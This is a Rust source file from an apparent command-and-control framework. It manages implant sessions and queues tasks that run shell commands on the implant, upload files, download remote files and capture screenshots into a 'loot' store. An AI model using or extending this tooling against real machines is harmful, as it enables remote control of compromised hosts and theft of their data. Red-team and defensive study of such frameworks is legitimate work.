//! The session and task model: sessions are values (background/interact), and
//! tasking returns typed evidence (`{ stdout, stderr, exit, evidence }`).

use std::collections::HashMap;
use std::sync::{Arc, Condvar, Mutex};
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};
use serde_json::json;

use super::error::C2Error;
use super::state::{OutgoingTask, SharedState, TaskInner};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum SessionMode {
    Background,
    Interact,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum TaskStatus {
    Queued,
    Running,
    Done,
    Failed,
}

/// Typed result of a task: process output plus structured evidence.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Evidence {
    pub stdout: String,
    pub stderr: String,
    pub exit: i32,
    #[serde(default)]
    pub evidence: HashMap<String, String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SessionSummary {
    pub id: u64,
    pub mode: SessionMode,
    pub peer: String,
    pub fingerprint: String,
    pub connected: bool,
}

/// A task submitted to an implant session.
pub struct C2Task {
    shared: Arc<Mutex<SharedState>>,
    cv: Arc<Condvar>,
    task_id: u64,
    session_id: u64,
    op: String,
}

impl C2Task {
    pub(crate) fn new(
        shared: Arc<Mutex<SharedState>>,
        cv: Arc<Condvar>,
        task_id: u64,
        session_id: u64,
        op: String,
    ) -> Self {
        C2Task {
            shared,
            cv,
            task_id,
            session_id,
            op,
        }
    }

    pub fn id(&self) -> u64 {
        self.task_id
    }

    pub fn op(&self) -> &str {
        &self.op
    }

    pub fn status(&self) -> TaskStatus {
        let guard = self.shared.lock().unwrap();
        guard
            .tasks
            .get(&self.task_id)
            .map(|t| t.status)
            .unwrap_or(TaskStatus::Failed)
    }

    pub fn result(&self) -> Option<Evidence> {
        let guard = self.shared.lock().unwrap();
        guard
            .tasks
            .get(&self.task_id)
            .and_then(|t| t.result.clone())
    }

    /// Block until the task completes or 60 seconds pass.
    pub fn wait(&self) -> Result<Evidence, C2Error> {
        self.wait_timeout(Duration::from_secs(60))
    }

    /// Block until the task completes or `timeout` elapses.
    pub fn wait_timeout(&self, timeout: Duration) -> Result<Evidence, C2Error> {
        let deadline = Instant::now() + timeout;
        let mut guard = self.shared.lock().unwrap();
        loop {
            if let Some(task) = guard.tasks.get(&self.task_id) {
                if let Some(evidence) = &task.result {
                    return Ok(evidence.clone());
                }
            }
            if !guard.sessions.contains_key(&self.session_id) {
                return Err(C2Error::NotConnected(format!(
                    "session {} is gone while waiting for task {}",
                    self.session_id, self.task_id
                )));
            }
            let now = Instant::now();
            if now >= deadline {
                return Err(C2Error::TimedOut(format!(
                    "task {} (op {}) did not complete",
                    self.task_id, self.op
                )));
            }
            let (g, _) = self.cv.wait_timeout(guard, deadline - now).unwrap();
            guard = g;
        }
    }
}

/// A connected implant session.
pub struct C2Session {
    shared: Arc<Mutex<SharedState>>,
    cv: Arc<Condvar>,
    session_id: u64,
}

impl C2Session {
    pub(crate) fn new(shared: Arc<Mutex<SharedState>>, cv: Arc<Condvar>, session_id: u64) -> Self {
        C2Session {
            shared,
            cv,
            session_id,
        }
    }

    pub fn id(&self) -> u64 {
        self.session_id
    }

    pub fn mode(&self) -> Option<SessionMode> {
        let guard = self.shared.lock().unwrap();
        guard.sessions.get(&self.session_id).map(|s| s.mode)
    }

    pub fn peer(&self) -> Option<String> {
        let guard = self.shared.lock().unwrap();
        guard.sessions.get(&self.session_id).map(|s| s.peer.clone())
    }

    pub fn fingerprint(&self) -> Option<String> {
        let guard = self.shared.lock().unwrap();
        guard
            .sessions
            .get(&self.session_id)
            .map(|s| s.fingerprint.clone())
    }

    /// Focus the session: subsequent `exec`/`shell` calls block until they finish.
    pub fn interact(&self) -> Result<(), C2Error> {
        self.set_mode(SessionMode::Interact)
    }

    /// Detach the session: subsequent tasking returns immediately with a task handle.
    pub fn background(&self) -> Result<(), C2Error> {
        self.set_mode(SessionMode::Background)
    }

    fn set_mode(&self, mode: SessionMode) -> Result<(), C2Error> {
        let mut guard = self.shared.lock().unwrap();
        let session = guard
            .sessions
            .get_mut(&self.session_id)
            .ok_or_else(|| C2Error::NotConnected(format!("no session {}", self.session_id)))?;
        session.mode = mode;
        Ok(())
    }

    /// Run a command in the implant's shell, returning a task.
    pub fn exec(&self, cmd: &str) -> Result<C2Task, C2Error> {
        let task = self.submit("shell", json!({ "cmd": cmd }))?;
        if self.is_interact() {
            task.wait()?;
        }
        Ok(task)
    }

    /// Alias of `exec` for shell commands.
    pub fn shell(&self, cmd: &str) -> Result<C2Task, C2Error> {
        self.exec(cmd)
    }

    /// Upload a local file to the implant, waiting for confirmation.
    pub fn upload(&self, local: &str, remote: &str) -> Result<C2Task, C2Error> {
        let data =
            std::fs::read(local).map_err(|e| C2Error::Io(format!("reading {local}: {e}")))?;
        let data_b64 = base64::encode(&data);
        let task = self.submit(
            "upload",
            json!({ "remote_path": remote, "data_base64": data_b64 }),
        )?;
        task.wait()?;
        Ok(task)
    }

    /// Download a remote file to `local`, waiting for it to arrive.
    pub fn download(&self, remote: &str, local: &str) -> Result<C2Task, C2Error> {
        let task = self.submit("download", json!({ "remote_path": remote }))?;
        let evidence = task.wait()?;
        if let Some(data_b64) = evidence.evidence.get("data_base64") {
            let bytes = base64::decode(data_b64)
                .map_err(|e| C2Error::Protocol(format!("bad download payload: {e}")))?;
            std::fs::write(local, &bytes)
                .map_err(|e| C2Error::Io(format!("writing {local}: {e}")))?;
            let tag = self.source_tag();
            let mut guard = self.shared.lock().unwrap();
            guard.loot.add_file(local, bytes, &tag);
        }
        Ok(task)
    }

    /// Capture a screenshot on the implant; it lands in the loot store.
    pub fn screenshot(&self) -> Result<C2Task, C2Error> {
        let task = self.submit("screenshot", json!({}))?;
        let evidence = task.wait()?;
        if let Some(data_b64) = evidence.evidence.get("data_base64") {
            let bytes = base64::decode(data_b64)
                .map_err(|e| C2Error::Protocol(format!("bad screenshot payload: {e}")))?;
            let tag = self.source_tag();
            let mut guard = self.shared.lock().unwrap();
            guard.loot.add_screenshot(bytes, &tag);
        }
        Ok(task)
    }

    fn source_tag(&self) -> String {
        let guard = self.shared.lock().unwrap();
        guard
            .sessions
            .get(&self.session_id)
            .map(|s| format!("session {} ({})", s.id, s.peer))
            .unwrap_or_else(|| format!("session {}", self.session_id))
    }

    fn is_interact(&self) -> bool {
        let guard = self.shared.lock().unwrap();
        guard
            .sessions
            .get(&self.session_id)
            .map(|s| s.mode == SessionMode::Interact)
            .unwrap_or(false)
    }

    fn submit(&self, op: &str, args: serde_json::Value) -> Result<C2Task, C2Error> {
        let task_id;
        {
            let mut guard = self.shared.lock().unwrap();
            if guard.simulation {
                return Err(C2Error::Simulation(format!(
                    "tasking ({op}) refused in simulation mode"
                )));
            }
            task_id = guard.next_task_id;
            guard.next_task_id += 1;
            {
                let session = guard.sessions.get_mut(&self.session_id).ok_or_else(|| {
                    C2Error::NotConnected(format!("no session {}", self.session_id))
                })?;
                if !session.connected {
                    return Err(C2Error::NotConnected(format!(
                        "session {} is disconnected",
                        self.session_id
                    )));
                }
                session.outgoing.push_back(OutgoingTask {
                    id: task_id,
                    op: op.to_string(),
                    args,
                });
            }
            guard.tasks.insert(
                task_id,
                TaskInner {
                    status: TaskStatus::Queued,
                    result: None,
                    session_id: self.session_id,
                    op: op.to_string(),
                },
            );
        }
        Ok(C2Task::new(
            Arc::clone(&self.shared),
            Arc::clone(&self.cv),
            task_id,
            self.session_id,
            op.to_string(),
        ))
    }
}
